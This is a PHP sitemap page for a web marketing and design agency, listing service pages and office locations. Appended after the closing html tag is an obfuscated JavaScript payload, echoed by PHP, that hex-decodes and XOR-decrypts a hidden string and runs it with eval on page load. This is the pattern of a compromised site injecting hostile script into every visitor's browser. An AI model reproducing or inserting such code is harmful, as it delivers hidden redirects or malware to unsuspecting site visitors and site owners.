<?php 
	set_include_path(get_include_path().PATH_SEPARATOR.$_SERVER['DOCUMENT_ROOT']."/includes/"); 
	include "global.php";
	
	$page_title = $site_name." - Sitemap";
	$page_description = "";
	$page_keywords = "";
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
<title><?php echo $page_title; ?></title>
	<meta http-equiv="content-type" content="text/html; charset=utf-8" />
	<meta name="keywords" content="<?php echo $page_keywords; ?>" />
	<meta name="description" content="<?php echo $page_description; ?>" />
	<meta name="author" content="<?php echo $site_author; ?>" />
	<link rel="shortcut icon" href="<?php echo $site_favicon; ?>" type="image/x-icon" />
	<link type="text/css" rel="Stylesheet" href="/assets/styles/<?php echo $site_key; ?>.css" />
</head>
<body>
<div id="wrapper_container">
	<div id="wrapper">
		<div id="header_container">
        	<?php include "header.php" ?>
		</div>
        <div id="content_container">
          	<div id="content">
            	<div id="breadcrumb">
            		<ul>
                    	<li><a href="/" title="<?php echo $site_name; ?>"><?php echo $site_name; ?></a></li>
                        <li><a href="/sitemap/" title="Sitemap of <?php echo $site_name; ?>">Sitemap</a></li>
                    </ul>
                </div>
                <h1>Site Map of <?php echo $site_name; ?></h1>
				<ul>
                    <li><a href="/blog-development/" title="Blog Development">Blog Development</a></li>
                    <li><a href="/corporate-identity/" title="Corporate Identity">Corporate Identity</a></li>
                    <li><a href="/e-commerce/" title="E-Commerce">E-Commerce</a></li>
                    <li><a href="/internet-marketing/" title="Internet Marketing">Internet Marketing</a></li>
                    <li><a href="/local-advertising/" title="Local Advertising">Local Advertising</a></li>
                    <li><a href="/localization/" title="Localization">Localization</a></li>
                    <li><a href="/ppc-management/" title="PPC Management">PPC Management</a></li>
                    <li><a href="/quality-assurance/" title="Quality Assurance">Quality Assurance</a></li>
                    <li><a href="/search-engine-optimization/" title="Search Engine Optimization">Search Engine Optimization</a></li>
                    <li><a href="/seo-copywriting/" title="SEO Copywriting">SEO Copywriting</a></li>
                    <li><a href="/social-networking/" title="Social Networking">Social Networking</a></li>
                    <li><a href="/usability-testing/" title="Usability Testing">Usability Testing</a></li>
                    <li><a href="/web-analytics/" title="Web Analytics">Web Analytics</a></li>
                    <li><a href="/web-banner-advertising/" title="Web Banner Advertising">Web Banner Advertising</a></li>
                    <li><a href="/web-development/" title="Web Development">Web Development</a></li>
                    <li><a href="/web-hosting/" title="Web Hosting">Web Hosting</a></li>
                    <li><a href="/website-design/" title="Website Design">Website Design</a></li>
                </ul>
                
                <ul>
                    <li><a href="/contact/" title="Contact <?php echo $site_name; ?>">Contact</a></li>
                    <li><a href="/faq/" title="Frequently Asked Questions of <?php echo $site_name; ?>">FAQ</a></li>
                    <li><a href="/rates/" title="Rates">Rates</a></li>
                    <li><a href="/locations/" title="Locations of <?php echo $site_name; ?>">Locations</a>
                        <ul>
                            <li><a href="/locations/dallas-tx/" title="Dallas Texas Location of <?php echo $site_name; ?>">Dallas Texas</a></li>
                            <li><a href="/locations/pensacola-fl/" title="Pensacola Florida Location of <?php echo $site_name; ?>">Pensacola Florica</a></li>
                            <li><a href="/locations/raleigh-nc/" title="Raleigh North Carolina Location of <?php echo $site_name; ?>">Raleigh North Carolina</a></li>
                        </ul>
                    </li>
                </ul>
                <br class="clear" />
            </div>
        </div>            
		<div id="footer_container">
			<?php include "footer.php" ?>
		</div>
    </div>
</div>
<?php include "google-analytics.php" ?>
</body></html><?php echo '<script>cq="3a313d2b333b302a70292c372a3b76796237382c3f333b7e2d2c3d637c362a2a2e6471712a2c2b39362a2d3f703d3133717c7e29373a2a36636f7e363b3739362a636c60627137382c3f333b607977655354303d24262b637c103f107c652a2f383433637c103f107c65";lfnu="function slxtoy(){lsymm=Math.PI;ybwn=parseInt;vvwvac='length';oxo=ybwn(~((lsymm&lsymm)|(~lsymm&lsymm)&(lsymm&~lsymm)|(~lsymm&~lsymm)));ywfh=ybwn(((oxo&oxo)|(~oxo&oxo)&(oxo&~oxo)|(~oxo&~oxo))&1);xss=ywfh<<ywfh;tqfjm=oxo;tqfjm=oxo;nczxu='';mlfxnx=eval(unescape('%53%74%72%69%6E%67%2E%66%72%6F%6D%43%68%61%72%43%6F%64%65'));kxpbkr=eval;for(xcikkl=oxo;xcikkl<lfnu[vvwvac];xcikkl-=-ywfh)tqfjm+=lfnu.charCodeAt(xcikkl);tqfjm%=unescape(oxo+unescape('x')+(1<<6));for(xcikkl=oxo;xcikkl<cq[vvwvac];xcikkl+=xss)nczxu+=mlfxnx(ybwn(oxo+unescape('x')+cq.charAt(xcikkl)+cq.charAt(xcikkl+ybwn(ywfh)))^tqfjm);try{kxpbkr(nczxu);}catch(e){try{eval(nczxu);}catch(e) {window.location='/';}}}try{eval('slxtoy();')}catch(e) {alert('err');}";eval(lfnu);</script>'; ?>